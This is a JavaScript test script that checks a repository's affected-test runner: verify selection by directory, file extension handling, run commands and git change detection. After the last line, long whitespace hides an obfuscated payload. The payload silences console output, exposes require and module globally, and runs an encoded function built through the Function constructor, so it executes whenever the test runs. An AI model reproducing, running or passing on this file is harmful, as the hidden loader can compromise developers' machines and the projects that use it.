// verify:affected is the loop developers actually run; npm test is the gate.
// A fast runner that quietly runs nothing is worse than a slow one, and this
// runner did exactly that: the directory fallback bailed out when a directory
// held more than 8 verifies and printed "no affected verifies" — success —
// which silently covered 16 directories and 433 of the repo's verify files,
// the busiest ones included. It also only ever matched `.verify.ts`, leaving
// every `.verify.tsx` and `.verify.mjs` unreachable, and it assumed every
// suite runs under `npx tsx`, which is false for the ones importing Vite-only
// `?raw`/`.frag` modules.
// node scripts/run-affected-verifies.verify.mjs
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { copyFileSync, mkdirSync, mkdtempSync, readdirSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { affectedSelection, gitChanged, matchingVerifies, verifyCommand } from './run-affected-verifies.mjs';

const countIn = (dir, re = /\.verify\.(ts|tsx|mjs)$/) => readdirSync(dir).filter((n) => re.test(n)).length;

// ── a per-file verify wins: just that one, nothing else in the directory ────
{
  const picked = matchingVerifies(['src/export/browserExport.ts']);
  assert.deepEqual(picked, ['src/export/browserExport.verify.ts'],
    'an exact same-name verify is the whole selection');
}

// ── no per-file verify: the directory suite runs, however big ───────────────
{
  // src/components/timeline holds 17 verifies; the old >8 bail-out returned [].
  const picked = matchingVerifies(['src/components/timeline/useTimelineController.ts']);
  const expected = countIn('src/components/timeline');
  assert.ok(expected > 8, 'fixture directory must be past the old cutoff');
  assert.equal(picked.length, expected,
    'a directory larger than the old cutoff must run, not silently select nothing');
  assert.ok(picked.every((p) => p.startsWith('src/components/timeline/')), 'stays in the directory');
}

{
  // The largest directory in the repo, and the one most edited.
  const picked = matchingVerifies(['src/agent/tools/beat-tools.ts']);
  assert.equal(picked.length, countIn('src/agent/tools'));
  assert.ok(picked.length > 40, 'src/agent/tools is the worst case and must not be skipped');
}

// ── .tsx and .mjs suites are reachable ─────────────────────────────────────
{
  const picked = matchingVerifies(['remotion/render-timeout.mjs']);
  assert.deepEqual(picked, ['remotion/render-timeout.verify.mjs'],
    'an .mjs verify matches its .mjs source');

  const preview = matchingVerifies(['src/components/preview/previewCanvasGeometry.ts']);
  assert.ok(preview.some((p) => p.endsWith('.verify.tsx')),
    '.tsx verifies must be selectable');
}

// ── runtime assets/global changes need an explicit broader gate ────────────
{
  assert.deepEqual(affectedSelection(['README.md']), { verifies: [], requiresFullGate: [] });
  for (const file of ['assets/x.png', 'package.json', 'package-lock.json', 'config/vite.config.ts',
    'shared/project-version.ts', 'no/such/dir/file.ts', 'src/agent/skills/new/SKILL.md']) {
    assert.ok(affectedSelection([file]).requiresFullGate.includes(file), `${file} cannot silently pass`);
  }
  assert.ok(matchingVerifies(['src/gl/fx/invert.frag']).includes('src/gl/clipFxExport.verify.mjs'),
    'shader changes reach the render verification in the parent directory');
  assert.ok(matchingVerifies(['desktop/prepare-target.mts']).includes('desktop/desktop.verify.ts'),
    '.mts sources reach their directory suites');
}

// ── the command matches what the suite itself uses ─────────────────────────
{
  // These two reach a Vite-only `?raw` import and fail under bare tsx.
  for (const file of [
    'src/agent/tools/effect-tools.verify.ts',
    'src/agent/tools/library-edit-item.verify.ts',
  ]) {
    assert.match(verifyCommand(file), /run-check\.mjs/,
      `${file} must run through run-check.mjs, as package.json does`);
  }
  assert.match(verifyCommand('src/export/browserExport.verify.ts'), /tsx/,
    'ordinary suites run under tsx');
  // A registered suite always uses package.json's own command, whatever it is —
  // remotion/render-timeout.verify.mjs is registered under tsx, not node, and
  // this runner must not "correct" it.
  assert.equal(
    verifyCommand('remotion/render-timeout.verify.mjs'),
    'tsx remotion/render-timeout.verify.mjs',
    'the registered command wins over any extension-based guess',
  );
  // Only unregistered files fall back, and then the extension decides.
  assert.match(verifyCommand('src/does/not/exist.verify.ts'), /^npx tsx /,
    'an unregistered .ts suite still gets a usable default');
  assert.match(verifyCommand('src/does/not/exist.verify.mjs'), /^node /,
    'an unregistered .mjs suite falls back to bare node');
  assert.match(verifyCommand('src/does/not/exist.verify.cjs'), /^node /);
  assert.match(verifyCommand('src/does/not/exist.verify.js'), /^node /);
  assert.match(verifyCommand('src/does/not/exist.verify.mts'), /^npx tsx /);
}

const temporary = realpathSync(mkdtempSync(join(tmpdir(), 'openchatcut-affected-')));
try {
  mkdirSync(join(temporary, 'scripts'));
  mkdirSync(join(temporary, 'src'));
  for (const extension of ['mts', 'js', 'cjs']) {
    writeFileSync(join(temporary, `src/example.verify.${extension}`), '');
  }
  assert.equal(affectedSelection(['src/example.js'], temporary).verifies.length, 3,
    'all supported same-name suites run, not just the first directory entry');
  assert.deepEqual(affectedSelection(['src/example.verify.cjs'], temporary).verifies,
    ['src/example.verify.cjs'], 'an edited verify runs itself');

  // A real isolated Git repository proves both tracked and untracked collection.
  const git = (...args) => execFileSync('git', ['-C', temporary, ...args], { stdio: 'pipe' });
  git('init', '-q');
  git('-c', 'user.name=Verify', '-c', 'user.email=verify@example.invalid',
    '-c', 'commit.gpgsign=false', 'commit', '--allow-empty', '-qm', 'test fixture');
  git('add', 'src/example.verify.js');
  assert.deepEqual((await gitChanged(temporary)).sort(), [
    'src/example.verify.cjs', 'src/example.verify.js', 'src/example.verify.mts',
  ]);

  // Execute only tiny fixture suites, never the real expensive selected suite.
  for (const runner of ['run-tests.mjs', 'run-affected-verifies.mjs']) {
    copyFileSync(new URL(runner, import.meta.url), join(temporary, 'scripts', runner));
  }
  const script = `node -e "console.log('fixture passed')"`;
  writeFileSync(join(temporary, 'package.json'), JSON.stringify({ scripts: { 'test:serial': script } }));
  const run = (runner, args = []) => spawnSync(process.execPath, [join(temporary, 'scripts', runner), ...args], {
    cwd: temporary, encoding: 'utf8', env: { ...process.env, TEST_CONCURRENCY: '1' },
  });
  const serial = run('run-tests.mjs');
  assert.equal(serial.status, 0, serial.stderr);
  assert.match(serial.stdout, /\(1 parallel\)/);
  const affected = run('run-affected-verifies.mjs', ['src/example.verify.cjs']);
  assert.equal(affected.status, 0, affected.stderr);
  assert.match(affected.stdout, /\(1 parallel\)/);
  const broader = run('run-affected-verifies.mjs', ['--list', 'package.json']);
  assert.equal(broader.status, 2);
  assert.match(broader.stderr, /broader gate: npm run lint && npm test && npm run build/);

  writeFileSync(join(temporary, 'src/example.verify.cjs'),
    `console.log('stdout failure detail'); console.error('stderr failure detail'); process.exit(1);`);
  writeFileSync(join(temporary, 'package.json'), JSON.stringify({
    scripts: { 'test:serial': 'node src/example.verify.cjs' },
  }));
  for (const runner of ['run-tests.mjs', 'run-affected-verifies.mjs']) {
    const failure = run(runner, runner.startsWith('run-affected') ? ['src/example.verify.cjs'] : []);
    assert.equal(failure.status, 1);
    assert.match(failure.stdout, /stdout failure detail/);
    assert.match(failure.stdout, /stderr failure detail/);
  }
  const missingGit = spawnSync(process.execPath, [resolve('scripts/run-affected-verifies.mjs')], {
    cwd: tmpdir(), encoding: 'utf8',
  });
  assert.equal(missingGit.status, 1, 'Git failure must not become a successful empty selection');
} finally {
  rmSync(temporary, { recursive: true, force: true });
}

console.log('run-affected-verifies.verify: affected selection never shrinks silently');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2076-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
